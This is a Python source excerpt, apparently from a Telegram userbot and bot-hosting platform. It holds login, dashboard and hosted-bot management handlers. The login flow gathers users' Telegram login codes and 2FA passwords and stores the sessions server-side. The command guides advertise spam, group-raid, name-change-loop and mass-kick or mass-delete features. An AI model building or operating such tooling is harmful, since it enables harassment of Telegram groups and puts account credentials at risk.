                    "already sent you a **code**.\n\n"
                    "Reply with that code here.\n\n"
                    "_Don't enter the code in any other chat/client — "
                    "Telegram blocks the login if the code is shared._",
                    parse_mode="Markdown",
                    reply_markup=self._login_kb(resend=True))
            elif existing.stage == "2fa":
                await self._reply(update,
                    "⚠️ You already have a login in progress — just send "
                    "your **2FA password** here.",
                    parse_mode="Markdown", reply_markup=self._login_kb())
            else:
                await self._reply(update,
                    "⚠️ You already have a login in progress.\n"
                    "Send the requested value, or cancel it below and start "
                    "again.",
                    parse_mode="Markdown", reply_markup=self._login_kb())
            return
        await self._clear_login(uid)
        flow = LoginFlow(uid, chat_id)
        self.logins[uid] = flow
        banner = ""
        if is_platform_owner(self.db, uid):
            banner = "👑 Owner account\n\n"
        elif tier(self.db, uid) == TIER_TRIAL:
            left = trial_days_left(self.db, uid)
            banner = f"🟢 Free trial active : _{left}d left_\n\n"
        elif tier(self.db, uid) == TIER_PREMIUM:
            banner = "⭐ Premium\n\n"
        await self._wizard_reply(update, flow,
            banner + f"🔑 {font3('API CREDENTIALS')} — Step 1/3\n\n"
            "Please send your Telegram **API ID** (the numeric ID from "
            "https://my.telegram.org/apps).\n\n"
            "Your credentials are used **only** for your own account and "
            "are stored securely for session restoration.\n\n"
            "More ways: `!connect <apiid> <apihash> <phone>`\n"
            "_(tap ❌ Cancel anytime)_",
            parse_mode="Markdown", reply_markup=self._login_kb())

    async def _cmd_cancel(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        if uid in self.bot_create:
            self.bot_create.pop(uid, None)
            await self._reply(update,
                "❎ **Wizard cancelled.**\n\n"
                "Ready when you are — host a new bot or head home:",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🤖 Clone a Bot (BotFather)",
                                          callback_data="clone")],
                    [InlineKeyboardButton("🏠 Home", callback_data="home")],
                ]))
            return
        if uid not in self.logins:
            await self._reply(update,
                "ℹ️ Nothing active to cancel — no login or wizard running.\n\n"
                "Choose an action below:",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔑 Connect Account",
                                          callback_data="connect")],
                    [InlineKeyboardButton("🤖 Clone a Bot (BotFather)",
                                          callback_data="clone")],
                    [InlineKeyboardButton("🧬 Host a Bot (Token)",
                                          callback_data="bot_host"),
                     InlineKeyboardButton("🏠 Home", callback_data="home")],
                ]))
            return
        text = ("❌ **Login cancelled**\n\n"
                "Nothing was connected and **no session was saved** on your "
                "account.\n\n"
                "Whenever you're ready, start a fresh login — it takes less "
                "than a minute.")
        wizard = self._wizard.get(uid)
        await self._clear_login(uid)
        bot = self._initialized_bot()
        if wizard is not None and bot is not None:
            try:
                text = self._fancy_text(text)
                await bot.edit_message_text(
                    text, chat_id=wizard[0], message_id=wizard[1],
                    parse_mode="Markdown",
                    link_preview_options=LinkPreviewOptions(is_disabled=True),
                    reply_markup=self._cancel_done_kb())
                return
            except Exception:
                pass
        await self._reply(update, text, parse_mode="Markdown",
                          reply_markup=self._cancel_done_kb())

    def _status_text(self, uid: int) -> str:
        owner = self._account_owner_for(uid)
        if owner is None:
            return (f"👤 {font3('YOUR ACCOUNT')}\n\n"
                    "⚪ Status: Not connected\n\n"
                    "Tap the button below to connect.")
        s = self.manager.get_status(owner)
        raw = s.get("status")
        emoji = {"online": "🟢", "stopped": "⏹️", "starting": "⏳",
                 "connecting": "⏳", "reconnecting": "🔄",
                 "error": "🔴"}.get(raw, "⚪")
        pretty = {"online": "Running", "stopped": "Stopped",
                  "starting": "Starting", "connecting": "Connecting",
                  "reconnecting": "Reconnecting", "error": "Error"}.get(
                      raw, str(raw))
        lines = [
            f"👤 {font3('YOUR ACCOUNT')}",
            "",
            f"{emoji} Status: **{pretty}**",
        ]
        if s.get("phone"):
            lines.append(f"📱 Phone: `{mask_phone(s['phone'])}`")
        else:
            lines.append("📱 Phone: -")
        uptime = s.get("uptime") or 0
        lines.append(f"⚡ Uptime: {fmt_duration(uptime)}"
                     if uptime else "⚡ Uptime: -")
        lines.append(f"🔄 Reconnects: {s.get('reconnects') or 0}")
        name = s.get("me_name") or "_"
        if name != "_":
            lines.append(f"🎭 Logged as: {name}")
        return "\n".join(lines)

    def _health_text(self, uid: int) -> str:
        """Per-account live health card: userbot + hosted bots."""
        owner = self._account_owner_for(uid)
        if owner is None:
            return (f"❤️ {font3('ACCOUNT HEALTH')}\n\n"
                    "⚪ No account connected — tap Connect to get started.")
        s = self.manager.get_status(owner)
        raw = s.get("status")
        emoji = {"online": "🟢", "stopped": "⏹️", "starting": "⏳",
                 "connecting": "⏳", "reconnecting": "🔄",
                 "error": "🔴", "authorization_required": "🟡"}.get(raw, "⚪")
        lines = [
            f"❤️ {font3('ACCOUNT HEALTH')}",
            "",
            f"{emoji} Userbot: **{raw or 'unknown'}**",
            f"⚡ Uptime: {fmt_duration(s.get('uptime') or 0)}",
            f"🔄 Reconnects: {s.get('reconnects') or 0}",
            f"🔧 Active loops: {s.get('active_tasks') or 0}",
        ]
        if s.get("me_name"):
            lines.append(f"🎭 Logged as: {s['me_name']}")
        # hosted bots
        bot_running = bot_total = 0
        try:
            if self.host is not None:
                bl = self.host.tenant_bot_list(owner)
                for b in bl:
                    bot_total += 1
                    if b.get("running"):
                        bot_running += 1
        except Exception:
            pass
        lines.append("")
        lines.append(f"🧬 Hosted bots: **{bot_running}/{bot_total}** running")
        if bot_total and bot_running < bot_total:
            lines.append("⚠️ Some bots are down — use /hoststart to bring "
                         "them back online.")
        lines.append("")
        lines.append("Tap **Refresh** to reload live health.")
        return "\n".join(lines)

    def _dashboard_kb(self, uid: int = None) -> InlineKeyboardMarkup:
        """Per-user dashboard buttons. Green Start when the userbot is down,
        red Stop + Restart when it is running."""
        running = None
        if uid is not None:
            owner, s = self._dash_data(uid)
            if s is not None and s.get("status") != "not_connected":
                running = s.get("status") not in (
                    STATUS_STOPPED, STATUS_ERROR, STATUS_AUTH_REQUIRED)
        rows = [
            [InlineKeyboardButton("⚙️ Settings",
                                  callback_data="dash_settings"),
             InlineKeyboardButton("📊 Statistics",
                                  callback_data="dash_stats"),
             InlineKeyboardButton("❤️ Health",
                                  callback_data="dash_health")],
        ]
        if running is False:
            rows.append([InlineKeyboardButton("▶️ Start",
                                              callback_data="dash_start",
                                              style="success")])
        else:
            rows.append([InlineKeyboardButton("⏹ Stop",
                                              callback_data="dash_stop",
                                              style="danger"),
                         InlineKeyboardButton("🔄 Restart",
                                              callback_data="dash_restart",
                                              style="primary")])
        rows.append([InlineKeyboardButton("🔄 Refresh",
                                          callback_data="dash_status",
                                          style="primary")])
        rows.append([InlineKeyboardButton("🏠 Home",
                                          callback_data="home")])
        return InlineKeyboardMarkup(rows)

    def _health_kb(self, uid: int = None) -> InlineKeyboardMarkup:
        """Account Health card buttons: state-aware green Start / red Stop
        (+Restart), Refresh, Back to Dashboard and Home."""
        if uid is not None:
            owner, s = self._dash_data(uid)
            if s is None or s.get("status") == "not_connected":
                return InlineKeyboardMarkup([
                    [self._connect_btn()],
                    [InlineKeyboardButton("🏠 Home", callback_data="home")],
                ])
            running = s.get("status") not in (
                STATUS_STOPPED, STATUS_ERROR, STATUS_AUTH_REQUIRED)
        else:
            running = None
        rows = []
        if running is False:
            rows.append([InlineKeyboardButton("▶️ Start",
                                              callback_data="dash_start",
                                              style="success")])
        else:
            rows.append([InlineKeyboardButton("⏹ Stop",
                                              callback_data="dash_stop",
                                              style="danger"),
                         InlineKeyboardButton("🔄 Restart",
                                              callback_data="dash_restart",
                                              style="primary")])
        rows.append([InlineKeyboardButton("🔄 Refresh",
                                          callback_data="dash_health",
                                          style="primary")])
        rows.append([InlineKeyboardButton("◀️ Back to Dashboard",
                                          callback_data="status"),
                     InlineKeyboardButton("🏠 Home",
                                          callback_data="home")])
        return InlineKeyboardMarkup(rows)

    async def _cmd_status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        kb = self._dashboard_kb(update.effective_user.id)
        if self._account_owner_for(update.effective_user.id) is None:
            kb = InlineKeyboardMarkup(
                [[self._connect_btn()]] + list(kb.inline_keyboard))
        await self._reply(update,
                          self._quote_html(self._status_text(update.effective_user.id)),
                          parse_mode="HTML",
                          reply_markup=kb)

    def _dash_data(self, uid: int):
        owner = self._account_owner_for(uid)
        if owner is None:
            return None, None
        return owner, self.manager.get_status(owner)

    async def _dash_refresh(self, query, uid: int, note: str = ""):
        owner, s = self._dash_data(uid)
        if owner is None:
            await self._callback_reply(query,
                "⚪ Not connected. Tap the button to get started.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
            return
        text = self._status_text(uid)
        if note:
            text = f"{note}\n\n{text}"
        text = self._quote_html(text)
        editor = getattr(query.message, "edit_text", None)
        if editor is not None:
            try:
                await editor(text, parse_mode="HTML",
                             link_preview_options=LinkPreviewOptions(
                                 is_disabled=True),
                             reply_markup=self._dashboard_kb(uid))
                return
            except Exception:
                pass
        await self._callback_reply(query, text, parse_mode="HTML",
                                   reply_markup=self._dashboard_kb(uid))

    async def _cmd_startub(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        owner = self._account_owner_for(update.effective_user.id)
        if owner is None:
            await self._reply(update,
                "❌ No account connected. Tap the button to connect one.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
            return
        if self._admin_locked(owner):
            await self._reply(update,
                "🔒 **Admin has locked your controls** — you cannot start "
                "your userbot.\n\nContact support if you believe this is a "
                "mistake.",
                parse_mode="Markdown",
                reply_markup=self._dashboard_kb(update.effective_user.id))
            return
        inst = self.manager.get_instance(owner)
        if inst.status == "online":
            await self._reply(update, "✅ Your userbot is already running.",
                              reply_markup=self._dashboard_kb(
                                  update.effective_user.id))
            return
        await self._reply(update, "🚀 **Starting userbot...**\n⏳ Connecting…",
                          parse_mode="Markdown")
        await self.manager.start_instance(owner)
        await self._reply(update,
                          self._quote_html(self._status_text(update.effective_user.id)),
                          parse_mode="HTML",
                          reply_markup=self._dashboard_kb(
                              update.effective_user.id))

    async def _cmd_restart(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        owner = self._account_owner_for(update.effective_user.id)
        if owner is None:
            await self._reply(update,
                "❌ No account connected. Tap the button to connect one.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
            return
        if self._admin_locked(owner):
            await self._reply(update,
                "🔒 **Admin has locked your controls** — you cannot restart "
                "your userbot.\n\nContact support if you believe this is a "
                "mistake.",
                parse_mode="Markdown",
                reply_markup=self._dashboard_kb(update.effective_user.id))
            return
        inst = self.manager.get_instance(owner)
        await self._reply(update, "🔄 **Restarting userbot...**",
                          parse_mode="Markdown")
        await self.manager.restart_instance(owner)
        await self._reply(update,
                          self._quote_html(self._status_text(update.effective_user.id)),
                          parse_mode="HTML",
                          reply_markup=self._dashboard_kb(
                              update.effective_user.id))

    async def _cmd_stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        owner = self._account_owner_for(update.effective_user.id)
        if owner is None:
            await self._reply(update,
                "❌ No account connected. Tap the button to connect one.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[self._connect_btn()]]))
            return
        if self._admin_locked(owner):
            await self._reply(update,
                "🔒 **Admin has locked your controls** — you cannot stop "
                "your userbot.\n\nContact support if you believe this is a "
                "mistake.",
                parse_mode="Markdown",
                reply_markup=self._dashboard_kb(update.effective_user.id))
            return
        inst = self.manager.get_instance(owner)
        if inst.status in (STATUS_STOPPED,):
            await self._reply(update, "⏹️ Your userbot is already stopped.",
                              reply_markup=self._dashboard_kb(
                                  update.effective_user.id))
            return
        await self.manager.stop_instance(owner)
        await self._reply(update,
            "⏹️ Stopped (session kept). Use !startub or !restart to resume.",
            reply_markup=self._dashboard_kb(update.effective_user.id))

    async def _cmd_logout(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        uid = update.effective_user.id
        owner = self._account_owner_for(uid)
        if not self._is_premium(owner if owner is not None else uid):
            await self._reply(update,
                "⭐ This command is only available for **Premium** users.\n\n"
                "Your session is safe — tap **🛑 Stop Bot** instead "
                "(session kept).\n"
                "To upgrade, enter your Premium activation code here or ask "
                "an admin for one.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🛑 Stop Bot",
                                         callback_data="stop",
                                         style="danger")]]))
            return
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("✅ Yes, logout", callback_data="logout_yes"),
            InlineKeyboardButton("❌ Cancel", callback_data="logout_no"),
        ]])
        await self._reply(update,
            "⚠️ **Logout** permanently deletes your session file and account "
            "from this server. Continue?",
            parse_mode="Markdown", reply_markup=kb)

    async def _cmd_id(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await self._reply(update,
            self._quote_html(f"Your Telegram ID: `{update.effective_user.id}`"),
            parse_mode="HTML")

    async def _cmd_ping(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        from config import config
        rtt_ms = None
        try:
            bot = self._initialized_bot()
            if bot is not None:
                t0 = time.monotonic()
                await bot.get_me()
                rtt_ms = int((time.monotonic() - t0) * 1000)
        except Exception:
            rtt_ms = None
        if rtt_ms is None:
            await self._reply(update,
                f"🏓 **Pong!** — SUPREME v{config.PLATFORM_VERSION}\n"
                "📡 HTTP RTT: `-` (Telegram check skipped)",
                parse_mode="Markdown")
            return
        try:
            t1 = time.monotonic()
            sent = await self._reply(update,
                f"🏓 **Pong!** — SUPREME v{config.PLATFORM_VERSION}\n"
                f"📡 HTTP RTT: `{rtt_ms} ms`",
                parse_mode="Markdown")
        except Exception:
            return
        send_ms = int((time.monotonic() - t1) * 1000)
        try:
            if sent is not None:
                await sent.edit_text(
                    f"🏓 **Pong!** — SUPREME v{config.PLATFORM_VERSION}\n"
                    f"📡 HTTP RTT: `{rtt_ms} ms`\n"
                    f"• reply: `{send_ms} ms`",
                    parse_mode="Markdown")
        except Exception:
            pass

    # ------------------------------------------------------------------ #
    # hosted-bot control (BotHostManager)
    # ------------------------------------------------------------------ #
    async def _host_ready(self, update) -> bool:
        if not self._is_owner_admin(update.effective_user.id):
            await self._reply(update, "❌ Owner only.")
            return False
        if self.host is None:
            await self._reply(update,
                              "❌ Hosted-bot manager is not available.")
            return False
        return True

    async def _cmd_hoststatus(self, update: Update,
                              context: ContextTypes.DEFAULT_TYPE):
        if not await self._host_ready(update):
            return
        lines = [f"🤖 **Hosted bots** — {len(self.host.tokens)} tokens, "
                 f"running: {self.host.running}", ""]
        for line in self.host.status_lines():
            lines.append(f"• {line}")
        await self._reply(update, "\n".join(lines) or "no tenants",
                          parse_mode="Markdown")

    async def _cmd_hoststart(self, update: Update,
                             context: ContextTypes.DEFAULT_TYPE):
        if not await self._host_ready(update):
            return
        await self._reply(update, "🔄 Starting hosted bots…")
        try:
            await self.host.start_all()
            await self._reply(update, "✅ Hosted bots started.")
        except Exception as e:
            await self._reply(update, f"❌ Failed: {sanitize(str(e))[:200]}")

    async def _cmd_hoststop(self, update: Update,
                            context: ContextTypes.DEFAULT_TYPE):
        if not await self._host_ready(update):
            return
        await self._reply(update, "🛑 Stopping hosted bots…")
        try:
            await self.host.stop_all()
            await self._reply(update, "✅ Hosted bots stopped.")
        except Exception as e:
            await self._reply(update, f"❌ Failed: {sanitize(str(e))[:200]}")

    # ------------------------------------------------------------------ #
    # tenant bot hosting — view own bots (`!mybots`) + remove (`!unhost`)
    # Non-owners need an ACTIVE plan (trial or premium); no plan -> gate.
    # ------------------------------------------------------------------ #
    async def _require_host_service(self, update: Update, uid: int,
                                    resume: str) -> bool:
        """True when the user may manage hosted bots (owner or active plan)."""
        if self.host is None:
            await self._reply(update,
                "❌ Hosted-bot manager is not available.")
            return False
        if is_platform_owner(self.db, uid):
            return True
        if has_active_service(self.db, uid):
            return True
        self.pending_gate[uid] = resume
        await self._trial_offer(update, uid, resume)
        return False

    def _user_id(self, update: Update) -> int:
        if getattr(update, "effective_user", None) is not None:
            return update.effective_user.id
        q = getattr(update, "callback_query", None)
        if q is not None:
            return q.from_user.id
        return 0

    # ------------------------------------------------------------------ #
    # mybots dashboard — per-owner quote dashboard + per-bot manage panels
    # ------------------------------------------------------------------ #
    def _bot_ref(self, b: dict) -> str:
        return (b.get("username") or "").lstrip("@") or str(b.get("id") or "")

    def _bot_label(self, b: dict) -> str:
        return f"@{b['username']}" if b.get("username") \
            else str(b.get("id") or "?")

    async def _measure_latency(self, ref: str) -> "float | None":
        """Cached round-trip ms for one bot (10s TTL)."""
        now = time.monotonic()
        cached = self._lat_cache.get(ref)
        if cached and now - cached[0] < 10:
            return cached[1]
        try:
            ms = await self.host.bot_latency_ms(ref) if self.host else None
        except Exception:
            ms = None
        self._lat_cache[ref] = (now, ms)
        return ms

    def _mybots_dash_text(self, uid: int) -> str:
        """Quote-format dashboard: heading, counts, per-bot status."""
        bots = self.host.tenant_bot_list(uid)
        total = len(bots)
        active = sum(1 for b in bots if b.get("running"))
        stopped = total - active
        lines = ["YOUR HOSTED BOTS", "",
                 f"📦 **Total hosted:** {total}",
                 f"🟢 **Active:** {active}    ⏹ **Stopped:** {stopped}"]
        # Via self.host: this is the tenant's own dashboard, and reading
        # core directly showed "0 active loops" in sharded mode because the
        # loops live in the host shard process, not the lead.
        tasks = self.host.tenant_task_summary(uid)
        if tasks:
            lines.append(f"⚡ **Active loops:** {len(tasks)}")
        lines.append("")
        if not bots:
            lines += ["No bots hosted yet.",
                      "Host your first bot in seconds — tap below "
                      "or send a token from @BotFather.", ""]
            return "\n".join(lines)
        for b in bots:
            state = "🟢 running" if b.get("running") else "⏹ stopped"
            lines.append(f"• {self._bot_label(b)} — {state}")
        lines.append("")
        lines.append("👆 Tap a bot below to manage it.")
        return "\n".join(lines)

    def _mybots_dash_kb(self, uid: int) -> InlineKeyboardMarkup:
        bots = self.host.tenant_bot_list(uid)
        rows = []
        for b in bots:
            ref = self._bot_ref(b)
            if not ref:
                continue
            running = bool(b.get("running"))
            rows.append([InlineKeyboardButton(
                self._bot_label(b),
                callback_data=f"mng:{ref}",
                style="success" if running else "danger")])
        rows.append([
            InlineKeyboardButton("🧬 Host a Bot", callback_data="bot_host"),
            InlineKeyboardButton("🏠 Home", callback_data="home"),
        ])
        return InlineKeyboardMarkup(rows)

    async def _send_mybots_dash(self, uid: int, update=None, query=None):
        text = self._quote_html(self._mybots_dash_text(uid))
        kb = self._mybots_dash_kb(uid)
        if query is not None:
            editor = getattr(query.message, "edit_text", None)
            if editor is not None:
                try:
                    await editor(text, parse_mode="HTML",
                                 link_preview_options=LinkPreviewOptions(
                                     is_disabled=True),
                                 reply_markup=kb)
                    self._mng_msgs[uid] = (
                        getattr(query.message, "chat_id", None),
                        getattr(query.message, "message_id", None),
                    )
                    return
                except Exception:
                    pass
            sent = await self._callback_reply(query, text, parse_mode="HTML",
                                              reply_markup=kb)
        else:
            sent = self._reply(update, text, parse_mode="HTML",
                               reply_markup=kb)
            sent = await self._resolve_sent(sent)
        mid = getattr(sent, "message_id", None)
        cid = getattr(sent, "chat_id", None)
        if cid is not None and mid is not None:
            self._mng_msgs[uid] = (cid, mid)

    async def _cmd_mybots(self, update: Update,
                          context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        if not await self._require_host_service(update, uid, "mybots"):
            return
        if self.host is None:
            await self._reply(update, "❌ Hosted-bot manager is not available.")
            return
        await self._send_mybots_dash(uid, update=update)

    async def _cmd_mybots_panel(self, uid: int, ref: str,
                                update=None, query=None, note: str = ""):
        """Per-bot manage panel: info/stats + lifecycle + tool buttons."""
        if self.host is None:
            await self._callback_reply(query,
                "❌ Hosted-bot manager is not available right now.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("🏠 Home", callback_data="home")]]))
            return
        found = self.host.find_bot(ref)
        if found is None:
            await self._callback_reply(query,
                f"❌ `{ref}` is no longer hosted.",
                parse_mode="Markdown")
            await self._send_mybots_dash(uid, query=query)
            return
        token, app = found
        owner = self.host.owner_for_token(token)
        admin = self._is_owner_admin(uid)
        if owner != uid and not admin:
            await self._callback_reply(query,
                f"🔐 `{ref}` is not your bot.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("◀️ Back to my bots",
                                         callback_data="mybots"),
                    InlineKeyboardButton("🏠 Home", callback_data="home")]]))
            return
        running = bool(getattr(getattr(app, "updater", None), "running", False))
        uname = core.safe_bot_username(app.bot)
        bid = core.safe_bot_id(app.bot)
        label = f"@{uname}" if uname else str(bid or "?")
        ms = await self._measure_latency(ref)
        ms_txt = f"~{ms:.0f} ms" if ms is not None else "n/a"
        tasks = self.host.tenant_task_summary(owner)
        lines = [font3("MANAGE BOT"), "",
                 f"🤖 **{label}**",
                 f"🆔 ID: `{bid or '?'}`",
                 f"⚡ Latency: **{ms_txt}**",
                 f"🧵 Active loops: **{len(tasks)}**",
                 f"📊 Status: **{'🟢 running' if running else '⏹ stopped'}**",
                 ""]
        if note:
            lines.append(f"Note: {note}")
            lines.append("")
        lines.append("Choose an action below:")
        text = self._quote_html("\n".join(lines))
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("▶️ Start",
                                  callback_data=f"mng_act:start:{ref}",
                                  style="success"),
             InlineKeyboardButton("⏹ Stop",
                                  callback_data=f"mng_act:stop:{ref}",
                                  style="danger"),
             InlineKeyboardButton("🔄 Restart",
                                  callback_data=f"mng_act:restart:{ref}",
                                  style="primary")],
            [InlineKeyboardButton("🗑 Unhost",
                                  callback_data=f"mng_unhost:{ref}",
                                  style="danger"),
             InlineKeyboardButton("📖 Guide",
                                  callback_data="mng_guide"),
             InlineKeyboardButton("🔑 Token",
                                  callback_data=f"mng_token:{ref}")],
            [InlineKeyboardButton("🕊 Raise Request",
                                  callback_data=f"mng_req:{ref}"),
             InlineKeyboardButton("◀️ Back", callback_data="mybots"),
             InlineKeyboardButton("🏠 Home", callback_data="home")],
        ])
        if query is not None:
            editor = getattr(query.message, "edit_text", None)
            if editor is not None:
                try:
                    await editor(text, parse_mode="HTML",
                                 link_preview_options=LinkPreviewOptions(
                                     is_disabled=True),
                                 reply_markup=kb)
                    self._mng_msgs[uid] = (
                        getattr(query.message, "chat_id", None),
                        getattr(query.message, "message_id", None),
                    )
                    return
                except Exception:
                    pass
            sent = await self._callback_reply(query, text, parse_mode="HTML",
                                              reply_markup=kb)
        else:
            sent = self._reply(update, text, parse_mode="HTML",
                               reply_markup=kb)
            sent = await self._resolve_sent(sent)
        mid = getattr(sent, "message_id", None)
        cid = getattr(sent, "chat_id", None)
        if cid is not None and mid is not None:
            self._mng_msgs[uid] = (cid, mid)

    async def _hosted_token_view(self, query, uid: int, ref: str):
        """Send the bot's token in a spoiler — owner/admin only."""
        if self.host is None:
            await self._callback_reply(query, "❌ Not available right now.",
                                       parse_mode="Markdown",
                                       reply_markup=InlineKeyboardMarkup(
                                           [[InlineKeyboardButton(
                                               "🏠 Home",
                                               callback_data="home")]]))
            return
        found = self.host.find_bot(ref)
        if found is None:
            await self._callback_reply(query,
                f"❌ `{ref}` is no longer hosted.", parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("◀️ Back to my bots",
                                         callback_data="mybots"),
                    InlineKeyboardButton("🏠 Home",
                                         callback_data="home")]]))
            return
        token, app = found
        owner = self.host.owner_for_token(token)
        if owner != uid and not self._is_owner_admin(uid):
            await self._callback_reply(query,
                f"🔐 `{ref}` is not your bot — only its owner can view the token.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([[
                    InlineKeyboardButton("◀️ Back to my bots",
                                         callback_data="mybots"),
                    InlineKeyboardButton("🏠 Home",
                                         callback_data="home")]]))
            return
        uname = getattr(getattr(app, "bot", None), "username", None)
        label = f"@{uname}" if uname else str(core.safe_bot_id(app.bot) or "?")
        # tg-spoiler hides the token behind a tap-to-reveal
        await self._callback_reply(
            query,
            f"🔑 **{label}** token — send it in a private chat:\n\n"
            f"<blockquote><span class=\"tg-spoiler\">{token}</span></blockquote>\n\n"
            "Tap the block to reveal it. Never share tokens outside this chat.",
            parse_mode="HTML")

    async def _send_hosted_guide(self, query):
        """Well-formatted hosted-bot guide: prefixes, -r -d -q -t system,
        quick-start + command groups, in quote format."""
        text = (
            f"{font3('HOSTED BOT GUIDE')}\n\n"
            "Every hosted bot answers the same commands with `/`, `.`, `!` "
            "or `?` prefixes — e.g. `!nc1 hi` = `/nc1 hi`.\n\n"
            "**Quick start:** add the bot to a group, promote it admin, "
            "then run `!help` on the bot for its live command list.\n\n"
            "**Global flags** (append to any command):\n"
            "• `-r` — silent run + auto-delete trigger\n"
            "• `-d` — delete your command message\n"
            "• `-q` — send output to your DM\n"
            "• `-t 5m` — auto-delete replies after a duration "
            "(`s`,`m`,`min`,`h`,`hr`,`hour`,`d`)\n"
            "• `-b @bot1,@bot2` — target only those bots\n\n"
            "**NC core:** `nc1 nc2 nc3 nc4 nc5 knc anc fnc emonc`\n"
            "**Lang NC:** `hindinc urdunc engnc bengalnc biharinc chinesenc`\n"
            "**NC variants:** `ncheart ncflag dotzkeng nccurly timenc "
            "flowernc namenc wizard whitenc blacknc flagemo firenc hotnc "
            "waternc lavanc hellnc symbolnc flagncnc gamenc toolnc loopnc "
            "carnc handnc humannc moonnc kissnc foodnc animalnc goodncraid mync`\n"
            "**Spam:** `spam1 spam2 spam3 spam4 myspam raidspam picspam`\n"
            "**Slide:** `slide1 slide2 slide3`\n"
            "**Delete:** `del purge deluser delall deleteallhistory`\n"
            "**Moderation:** `ban unban mute unmute warn warnings "
            "setwarnlimit kick promote demote admin`\n"
            "**Protection:** `blocknc gcnclock gcncunlock`\n"
            "**React:** `react reactall reactuser`\n"
            "**Media/GC:** `gc pfp savephoto clearphotos listphotos`\n"
            "**Misc:** `godmode autoreply ai delay hi bye ping botstatus "
            "uptime stats`\n"
            "**Stop all:** `stopnc stopspam stopall`\n"
            "**Admin:** `admin checkadmin leaveall addsudo delsudo sudos`")
        await self._callback_reply(
            query, self._quote_html(text), parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("◀️ Back to my bots",
                                     callback_data="mybots")]]))

    async def _cmd_unhost(self, update: Update,
                          context: ContextTypes.DEFAULT_TYPE):
        uid = self._user_id(update)
        if not await self._require_host_service(update, uid, "unhost"):
            return
        args = self._cmd_args(update, context)
        if not args:
            await self._reply(update,
                "📌 ᴜsᴀɢᴇ: `!unhost <bot_id | @username | token>`\n\n"
                "See `!mybots` for your hosted bots.",
                parse_mode="Markdown")
            return
        admin = self._is_owner_admin(uid)
        ok, msg = await self.host.unhost_bot(uid, args[0],
                                             actor_is_admin=admin)
        await self._reply(update, ("✅ " if ok else "❌ ") + msg,
                          parse_mode="Markdown")

    # ------------------------------------------------------------------ #
    # inline bot deletion (pick → confirm → unhost + best-effort BotFather)
    # ------------------------------------------------------------------ #
    def _botdel_pick_kb(self, uid: int):
        """Selection keyboard listing the user's hosted bots."""
        rows = []
        for b in self.host.tenant_bot_list(uid):
            ref = b.get("username") or str(b.get("id") or "")
            if not ref:
                continue
            label = f"🗑 @{ref}" if b.get("username") else f"🗑 id {ref}"
            rows.append([InlineKeyboardButton(
                label, callback_data=f"botdel:{ref}")])
        if not rows:
            return None
        rows.append([InlineKeyboardButton(
            "❌ Cancel", callback_data="botdel:cancel")])
        return InlineKeyboardMarkup(rows)

    async def _send_command_guide(self, query, kind: str, page: int = 0):
        """Paginated in-bot reference for the two command runtimes."""
        userbot_pages = [
                (
                    "👤 USERBOT GUIDE · 1/4",
                    "Use `!` before each command.\n\n"
                    "**Getting Started:** `!ping` checks latency, `!stats` shows status, and `!help` displays the full list.\n"
                    "Use `h!command` to view usage and examples for a specific command.\n\n"
                    "**NC / Name Changes:**\n"
                    "`!opnc` `!ncemo` `!osnc` `!supremenc` `!spmnc` `!snc`\n"
                    "`!snc1` through `!snc6` provide different modes.\n"
                    "`!kengnc` runs a name text/emoji loop; `!delaync <sec>` sets its interval.\n"
                    "`!stopnc` stops all NC loops in the current chat.\n\n"
                    "**Spam:** `!spam`, `!spm`, `!rspm`, `!supremespam`, `!slidespam`, "
                    "`!mediaspam` and their corresponding stop commands. `!stopall` stops all active tasks in the current chat."
                ),
                (
                    "👤 USERBOT GUIDE · 2/4",
                    "**Replies / automation:**\n"
                    "`!reply`, `!rr`, `!flag`, `!hrr`, `!replygod`, `!replykeng`, `!swipe`, "
                    "`!replysupreme` and `!watchon` enable automated actions. Use their `stop...` commands to disable them.\n\n"
                    "**Locks:** `!lock` / `!unlock` apply to the current chat; `!glock` / `!gunlock` "
                    "apply globally. Features include links, stickers, GIFs, photos, files, "
                    "audio, videos, forwards, edittext, editmedia, allmedia, all.\n\n"
                    "**Reactions:** `!react <emoji>`, `!reacton`, `!reactoff`, `!stopreact`, `!listreact`.\n"
                    "**Auto-delete:** `!chup`, `!bol`, `!sabchup`, `!bhok`, `!safe` apply to the current chat; "
                    "`!gchup`, `!gbol`, `!gsabchup`, `!gbhok` use global mode."
                ),
                (
                    "👤 USERBOT GUIDE · 3/4",
                    "**Moderation:**\n"
                    "`!kick`, `!kickall`, `!ban`, `!unban`, `!mute`, `!unmute`, `!warn`, "
                    "`!del`, `!purge`, `!selfpurge`, `!tagall`, `!rules`, `!leave`.\n"
                    "`!delme [count]` deletes your messages; `!delme --chat <id>` targets another chat.\n\n"
                    "**Profile / groups:** `!copy`, `!normal`, `!changename`, `!changebio`, "
                    "`!groupname`, `!groupbio`, `!add`, `!removebots`, `!removeall`.\n\n"
